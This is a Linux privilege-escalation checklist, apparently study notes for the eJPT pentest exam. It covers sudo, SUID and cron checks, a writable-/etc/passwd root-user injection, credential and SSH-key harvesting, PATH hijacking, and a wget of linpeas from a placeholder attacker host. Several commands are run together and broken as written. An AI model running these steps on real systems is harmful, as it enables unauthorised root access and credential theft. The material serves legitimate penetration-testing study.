# eJPT — Linux Privesc Checklist

Run in order. Check off as you go. If linpeas is available, run it first and let it guide you — but still work through this manually.

---

## 0. Situational Awareness (do this first)

```bash
id && whoami
hostname
uname -a
cat /etc/os-release
ip a
```

- [ ] Note OS and kernel version — search for kernel CVEs if nothing else works
- [ ] Note network interfaces — are there more subnets reachable from here?

---

## 1. Sudo

```bash
sudo -l
```

- [ ] Any binary listed? → check [GTFOBins](https://gtfobins.github.io/)
- [ ] `NOPASSWD` on anything? → immediate escalation path
- [ ] `sudo su` or `sudo bash` available? → done

---

## 2. SUID Binaries

```bash
find / -perm -4000 -type f 2>/dev/null
```

- [ ] Cross-reference every result with [GTFOBins](https://gtfobins.github.io/)
- [ ] Look for non-standard binaries (anything outside `/bin`, `/usr/bin`)

---

## 3. Cron Jobs

```bash
cat /etc/crontab
cat /etc/cron.d/*
ls -la /var/spool/cron/crontabs/
```

- [ ] Any root-owned job calling a script?
- [ ] Is that script writable? `ls -la <script path>`
- [ ] If writable → append reverse shell payload

---

## 4. File Permissions

```bash
ls -la /etc/passwd
ls -la /etc/shadow
```

- [ ] `/etc/passwd` writable? → add new root user
    
    ```bash
    echo 'hacker:$(openssl passwd -1 password):0:0:root:/root:/bin/bash' >> /etc/passwdsu hacker
    ```
    
- [ ] `/etc/shadow` readable? → copy hashes → crack → [[07-CREDENTIALS]]

---

## 5. Credential Hunting

```bash
cat ~/.bash_history
cat /home/*/.bash_history
env
find /var/www -name "*.php" | xargs grep -l "password" 2>/dev/null
cat /var/www/html/config.php
cat /var/www/html/wp-config.php
find / -name ".env" 2>/dev/null
```

- [ ] Any plaintext passwords in history or configs?
- [ ] Any database credentials → try for local DB access or password reuse

---

## 6. SSH Keys

```bash
find /home -name "id_rsa" 2>/dev/null
find /root -name "id_rsa" 2>/dev/null
ls -la /home/*/.ssh/
cat /home/*/.ssh/authorized_keys
```

- [ ] Any private keys readable?
- [ ] `~/.ssh/authorized_keys` writable? → add your public key

---

## 7. Running Services (internal only)

```bash
ss -tulpn
ps aux | grep root
```

- [ ] Any service running on localhost that isn't exposed externally?
- [ ] Known vulnerable version running as root?

---

## 8. PATH Hijacking

- [ ] Any root script calling commands without full path?
    
    ```bash
    export PATH=/tmp:$PATHecho '/bin/bash' > /tmp/<command>chmod +x /tmp/<command>
    ```
    

---

## 9. Kernel Exploit (last resort)

```bash
uname -a
searchsploit linux kernel <version>
```

- [ ] Only try if nothing else works — can crash the machine
- [ ] Known CVEs: DirtyCow (2.x–4.8), overlayfs, PwnKit (CVE-2021-4034)

---

## 10. Automated

```bash
# Upload and run linpeas
wget http://<attacker>:8080/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh 2>/dev/null | tee linpeas_out.txt
```

- [ ] Check yellow/red findings first
- [ ] Don't chase every finding — prioritise sudo, SUID, cron